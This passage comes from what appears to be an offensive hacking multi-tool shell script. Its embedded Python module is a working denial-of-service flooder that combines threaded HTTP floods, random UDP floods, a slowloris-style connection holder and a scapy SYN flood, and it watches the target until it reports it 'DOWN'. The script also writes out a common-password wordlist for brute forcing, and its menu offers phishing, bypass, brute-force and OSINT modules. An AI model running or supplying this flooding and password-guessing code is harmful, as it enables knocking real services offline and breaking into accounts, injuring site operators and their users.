T,ROOT=sys.argv[1],sys.argv[2]=="root"; TH=100
CTX=ssl._create_unverified_context(); L=threading.Lock(); S={"h":0,"u":0,"s":0,"e":0}; RUN=True
UA=["Mozilla/5.0 (Linux; Android 13)","Mozilla/5.0 (Windows NT 10.0; Win64; x64)","curl/8.0"]
if T.startswith("http"):
    x=urllib.parse.urlparse(T); H=x.hostname; P=x.port or (443 if x.scheme=="https" else 80); PA=x.path or "/"; TLS=x.scheme=="https"; M="http"
else:
    h,_,p=T.partition(":"); H,P,PA,TLS,M=h,int(p) if p else 80,"/",False,"raw"
def bump(k):
    with L: S[k]+=1
def probe():
    try:
        s=socket.create_connection((H,P),timeout=5)
        if M=="http": s.sendall(f"GET {PA} HTTP/1.0\r\nHost: {H}\r\n\r\n".encode()); s.recv(1)
        s.close(); return True
    except Exception: return False
def hw():
    while RUN:
        try:
            s=socket.create_connection((H,P),timeout=6)
            if TLS: s=CTX.wrap_socket(s,server_hostname=H)
            s.sendall((f"GET {PA}?{random.randint(1,9999999)} HTTP/1.1\r\nHost: {H}\r\nUser-Agent: {random.choice(UA)}\r\nConnection: close\r\n\r\n").encode())
            try: s.recv(512)
            except Exception: pass
            s.close(); bump("h")
        except Exception: bump("e")
def uw():
    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
    while RUN:
        try: s.sendto(os.urandom(random.randint(64,1400)),(H,P)); bump("u")
        except Exception: bump("e")
def sw():
    socks=[]
    while RUN:
        try:
            s=socket.create_connection((H,P),timeout=5); s.sendall(f"GET /?{random.randint(0,9999)} HTTP/1.1\r\nHost: {H}\r\n".encode()); socks.append(s)
        except Exception: pass
        if len(socks)>200: socks=socks[-200:]
        for s in socks:
            try: s.send(b"X-a: b\r\n")
            except Exception: pass
        time.sleep(10)
def yw():
    from scapy.all import IP,TCP,send,RandShort
    while RUN:
        try:
            send(IP(dst=H)/TCP(sport=RandShort(),dport=P,flags="S"),count=200,verbose=0)
            with L: S["s"]+=200
        except Exception: bump("e")
def stop(*_):
    global RUN; RUN=False
signal.signal(signal.SIGINT,stop)
print(f"  {H}:{P} · {TH} threads\n")
print("  \033[1;32m[+]\033[0m alive\n" if probe() else "  \033[1;33m[!]\033[0m no answer\n")
for _ in range(TH): threading.Thread(target=hw,daemon=True).start()
for _ in range(8): threading.Thread(target=uw,daemon=True).start()
threading.Thread(target=sw,daemon=True).start()
if ROOT:
    try:
        for _ in range(4): threading.Thread(target=yw,daemon=True).start()
    except Exception: pass
st=time.time(); k=0; tot=0
while RUN:
    time.sleep(1); el=int(time.time()-st)
    with L: tot=S["h"]+S["u"]+S["s"]; e=S["e"]
    print(f"\r  [{el:>4}s] {tot:>7} pkts {tot//max(el,1):>5}/s err {e:<5}",end="",flush=True)
    if el%3==0 and el:
        if probe(): k=0
        else:
            k+=1
            if k>=4: RUN=False; print("\n\n  \033[1;31m██ DOWN ██\033[0m"); break
print(f"\n  {int(time.time()-st)}s — {tot} packets")
PY
  notify "dos finished"; pause; }

# ================= MAIN =================
seed_wl(){ [ -s "$WL/rockyou_mini.txt" ] && return
  printf '%s\n' 123456 password 12345678 qwerty 123456789 12345 1234 111111 1234567 dragon 123123 \
    baseball abc123 football monkey letmein 696969 shadow master 666666 qwertyuiop 123321 mustang \
    1234567890 michael 654321 superman 1qaz2wsx 7777777 fuckyou 121212 000000 qazwsx 123qwe killer \
    trustno1 jordan jennifer zxcvbnm asdfgh hunter buster soccer harley batman andrew tigger \
    sunshine iloveyou charlie robert thomas hockey ranger daniel starwars 112233 george computer \
    michelle jessica pepper 1111 zxcvbn 555555 11111111 131313 freedom 777777 pass maggie 159753 \
    aaaaaa ginger princess joshua cheese amanda summer love ashley nicole chelsea biteme matthew \
    access yankees dallas austin thunder taylor matrix admin admin123 root toor test guest > "$WL/rockyou_mini.txt"; }

main(){ seed_wl; load_plugins
  while :; do
    banner
    echo -e "${M}  ┌─────────────────┬─────────────────┬─────────────────┐${D}"
    echo -e "${M}  │${D} ${M}[${W}1${M}]${D} recon       ${M}│${D} ${M}[${W}7${M}]${D} brute      ${M}│${D} ${M}[${W}13${M}]${D} utils       ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}2${M}]${D} admin/db    ${M}│${D} ${M}[${W}8${M}]${D} web tools  ${M}│${D} ${M}[${W}14${M}]${D} generators  ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}3${M}]${D} grab+diff   ${M}│${D} ${M}[${W}9${M}]${D} osint      ${M}│${D} ${M}[${W}15${M}]${D} settings    ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}4${M}]${D} audit       ${M}│${D} ${M}[${W}10${M}]${D} dos       ${M}│${D} ${M}[${W}16${M}]${D} proxies     ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}5${M}]${D} bypasser    ${M}│${D} ${M}[${W}11${M}]${D} discord   ${M}│${D} ${M}[${W}17${M}]${D} scope       ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}6${M}]${D} phishing    ${M}│${D} ${M}[${W}12${M}]${D} crypto    ${M}│${D} ${M}[${W}18${M}]${D} batch       ${M}│${D}"
    echo -e "${M}  └─────────────────┴─────────────────┴─────────────────┘${D}"
    echo -e "   ${M}[${W}19${M}]${D} install   ${M}[${W}20${M}]${D} plugins   ${M}[${W}21${M}]${D} downloads   ${M}[${W}22${M}]${D} SOCIAL   ${M}[${W}23${M}]${D} update   ${M}[${W}0${M}]${D} exit"
    prompt; read -r c
    case $c in
      1)n_auto;;2)ad_find;;3)panel grab; item 1 "grab site"; item 2 "diff grabs"; read -rp "  ${C}▸${D} " x; [ "$x" = 1 ] && grab_site; [ "$x" = 2 ] && grab_diff;;
      4)menu_audit;;5)link_bypass;;6)menu_phish;;7)menu_brute;;8)menu_web;;9)menu_osint;;
      10)d_auto;;11)menu_discord;;12)menu_crypto;;13)menu_utils;;14)menu_gen;;15)settings;;
      16)proxy_mgr;;17)scope_edit;;18)batch_mode;;19)install_tools;;20)menu_plugins;;
      21)dl_menu;;22)social;;23)check_update;;0)cleanup; phish_stop; clear; exit 0;;
    esac
  done
}
main